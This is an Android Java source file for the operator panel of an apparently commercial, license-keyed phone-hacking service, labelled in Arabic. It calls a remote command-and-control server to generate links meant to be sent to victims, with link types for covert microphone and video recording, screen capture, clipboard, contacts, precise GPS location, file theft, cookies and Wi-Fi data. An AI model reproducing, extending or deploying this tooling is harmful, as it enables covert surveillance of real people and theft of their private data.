package com.panel.c2;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class FullHackActivity extends AppCompatActivity {
    private static final String SERVER = "https://seh-2.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());

    private String getLicenseKey() {
        String enc = getSharedPreferences("panel", MODE_PRIVATE).getString("license_key", "");
        if (enc.isEmpty()) return "";
        try {
            return new String(Base64.decode(enc, Base64.DEFAULT), StandardCharsets.UTF_8);
        } catch (Exception e) { return ""; }
    }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        if (getLicenseKey().isEmpty()) { finish(); return; }

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#07070A"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(44, 56, 44, 80);

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);

        GradientDrawable backBg = new GradientDrawable();
        backBg.setColor(Color.parseColor("#1A1A24"));
        backBg.setCornerRadius(20);

        Button back = new Button(this);
        back.setText("رجوع");
        back.setTextColor(Color.WHITE);
        back.setTextSize(13);
        back.setBackground(backBg);
        back.setPadding(30, 0, 30, 0);
        back.setOnClickListener(v -> finish());
        header.addView(back);

        TextView title = new TextView(this);
        title.setText("  اختراق هاتف كامل");
        title.setTextColor(Color.WHITE);
        title.setTextSize(22);
        title.setTypeface(null, Typeface.BOLD);
        header.addView(title);

        root.addView(header);

        TextView sub = new TextView(this);
        sub.setText("اختر الأداة لتوليد رابط");
        sub.setTextColor(Color.parseColor("#6C6C7A"));
        sub.setTextSize(13);
        sub.setPadding(0, 16, 0, 24);
        root.addView(sub);

        // زر الاختراق الشامل
        GradientDrawable fullBg = new GradientDrawable();
        fullBg.setColors(new int[]{
                Color.parseColor("#FF3B30"),
                Color.parseColor("#FF9500")});
        fullBg.setOrientation(GradientDrawable.Orientation.TL_BR);
        fullBg.setCornerRadius(40);

        LinearLayout fullCard = new LinearLayout(this);
        fullCard.setOrientation(LinearLayout.HORIZONTAL);
        fullCard.setBackground(fullBg);
        fullCard.setPadding(40, 44, 40, 44);
        fullCard.setGravity(Gravity.CENTER_VERTICAL);
        LinearLayout.LayoutParams fclp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        fclp.setMargins(0, 0, 0, 30);
        fullCard.setLayoutParams(fclp);
        fullCard.setOnClickListener(v -> generateLink(fullCard, "fullhack"));

        LinearLayout fullText = new LinearLayout(this);
        fullText.setOrientation(LinearLayout.VERTICAL);
        fullText.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));

        TextView fullTitle = new TextView(this);
        fullTitle.setText("اختراق شامل");
        fullTitle.setTextColor(Color.WHITE);
        fullTitle.setTextSize(22);
        fullTitle.setTypeface(null, Typeface.BOLD);
        fullText.addView(fullTitle);

        TextView fullSub = new TextView(this);
        fullSub.setText("كل شيء بصفحة واحدة: بطارية، IP، بصمة، كوكيز، موقع، كاميرا");
        fullSub.setTextColor(Color.parseColor("#FFE0D0"));
        fullSub.setTextSize(11);
        fullSub.setPadding(0, 6, 0, 0);
        fullText.addView(fullSub);

        fullCard.addView(fullText);

        TextView fullArrow = new TextView(this);
        fullArrow.setText("›");
        fullArrow.setTextColor(Color.WHITE);
        fullArrow.setTextSize(40);
        fullCard.addView(fullArrow);

        root.addView(fullCard);

        // الأدوات الفردية
        root.addView(makeServiceCard("اختراق الميكروفون", "30s Audio Recording", "#FF6B8B", "mic"));
        root.addView(makeServiceCard("اختراق الشاشة", "Screen Capture", "#9B59B6", "screen"));
        root.addView(makeServiceCard("اختراق الفيديو", "20s Video + Audio", "#E74C3C", "video"));
        root.addView(makeServiceCard("اختراق الحافظة", "Read Clipboard", "#1ABC9C", "clipboard"));
        root.addView(makeServiceCard("اختراق جهات الاتصال", "Contact List", "#F39C12", "contacts"));
        root.addView(makeServiceCard("تحديد الموقع الدقيق", "High Accuracy GPS", "#3498DB", "location"));
        root.addView(makeServiceCard("معلومات الجهاز", "Full Device Info", "#95A5A6", "device"));
        root.addView(makeServiceCard("سحب الملفات", "Upload Any File", "#FF9500", "files"));
        root.addView(makeServiceCard("كوكيز + Local Storage", "Extract Cookies & Storage", "#8E44AD", "cookies"));
        root.addView(makeServiceCard("شبكة الواي فاي", "Wi-Fi + IP + DNS", "#16A085", "wifi"));

        scroll.addView(root);
        setContentView(scroll);
    }

    private LinearLayout makeServiceCard(String title, String subtitle, String colorHex, String type) {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#111116"));
        bg.setCornerRadius(36);
        bg.setStroke(2, Color.parseColor("#1E1E28"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(32, 32, 32, 32);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.setMargins(0, 0, 0, 20);
        card.setLayoutParams(clp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);

        GradientDrawable dotBg = new GradientDrawable();
        dotBg.setColor(Color.parseColor(colorHex));
        dotBg.setCornerRadius(50);
        android.view.View dot = new android.view.View(this);
        dot.setBackground(dotBg);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(14, 14);
        dlp.setMargins(0, 0, 20, 0);
        dot.setLayoutParams(dlp);
        row.addView(dot);

        LinearLayout textBox = new LinearLayout(this);
        textBox.setOrientation(LinearLayout.VERTICAL);
        textBox.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));

        TextView titleView = new TextView(this);
        titleView.setText(title);
        titleView.setTextColor(Color.WHITE);
        titleView.setTextSize(16);
        titleView.setTypeface(null, Typeface.BOLD);
        textBox.addView(titleView);

        TextView subView = new TextView(this);
        subView.setText(subtitle);
        subView.setTextColor(Color.parseColor("#6C6C7A"));
        subView.setTextSize(11);
        subView.setPadding(0, 6, 0, 0);
        textBox.addView(subView);

        row.addView(textBox);
        card.addView(row);

        card.setOnClickListener(v -> generateLink(card, type));
        return card;
    }

    private void generateLink(LinearLayout card, String type) {
        for (int i = card.getChildCount() - 1; i >= 0; i--) {
            if ("linkrow".equals(card.getChildAt(i).getTag())) {
                card.removeViewAt(i);
            }
        }

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setTag("linkrow");
        row.setPadding(0, 24, 0, 0);

        GradientDrawable linkBg = new GradientDrawable();
        linkBg.setColor(Color.parseColor("#0A0A0F"));
        linkBg.setCornerRadius(20);
        linkBg.setStroke(1, Color.parseColor("#1E1E28"));

        TextView linkView = new TextView(this);
        linkView.setText("جاري التوليد...");
        linkView.setTextColor(Color.parseColor("#0A84FF"));
        linkView.setTextSize(13);
        linkView.setPadding(28, 26, 28, 26);
        linkView.setBackground(linkBg);
        linkView.setTextIsSelectable(true);
        LinearLayout.LayoutParams lpLink = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        linkView.setLayoutParams(lpLink);
        row.addView(linkView);

        GradientDrawable copyBg = new GradientDrawable();
        copyBg.setColor(Color.parseColor("#34C759"));
        copyBg.setCornerRadius(20);

        Button copyBtn = new Button(this);
        copyBtn.setText("نسخ");
        copyBtn.setTextColor(Color.WHITE);
        copyBtn.setTextSize(13);
        copyBtn.setTypeface(null, Typeface.BOLD);
        copyBtn.setBackground(copyBg);
        copyBtn.setEnabled(false);
        LinearLayout.LayoutParams lpCopy = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lpCopy.setMargins(12, 0, 0, 0);
        copyBtn.setLayoutParams(lpCopy);
        row.addView(copyBtn);

        card.addView(row);

        final String[] linkHolder = {""};
        final String licenseKey = getLicenseKey();

        copyBtn.setOnClickListener(v -> {
            if (linkHolder[0].isEmpty()) return;
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            cm.setPrimaryClip(ClipData.newPlainText("link", linkHolder[0]));
            Toast.makeText(FullHackActivity.this, "تم نسخ الرابط", Toast.LENGTH_SHORT).show();
        });

        new Thread(() -> {
            try {
                String url = SERVER + "/newlink?type=" + type;
                if (!licenseKey.isEmpty()) url += "&key=" + licenseKey;

                String resp = httpGet(url);
                JSONObject j = new JSONObject(resp);
                String link = j.getString("url");
                linkHolder[0] = link;

                ui.post(() -> {
                    linkView.setText(link);
                    copyBtn.setEnabled(true);
                });
            } catch (Exception e) {
                ui.post(() -> {
                    linkView.setText("خطأ: تحقق من رابط السيرفر");
                    copyBtn.setEnabled(false);
                });
            }
        }).start();
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }
}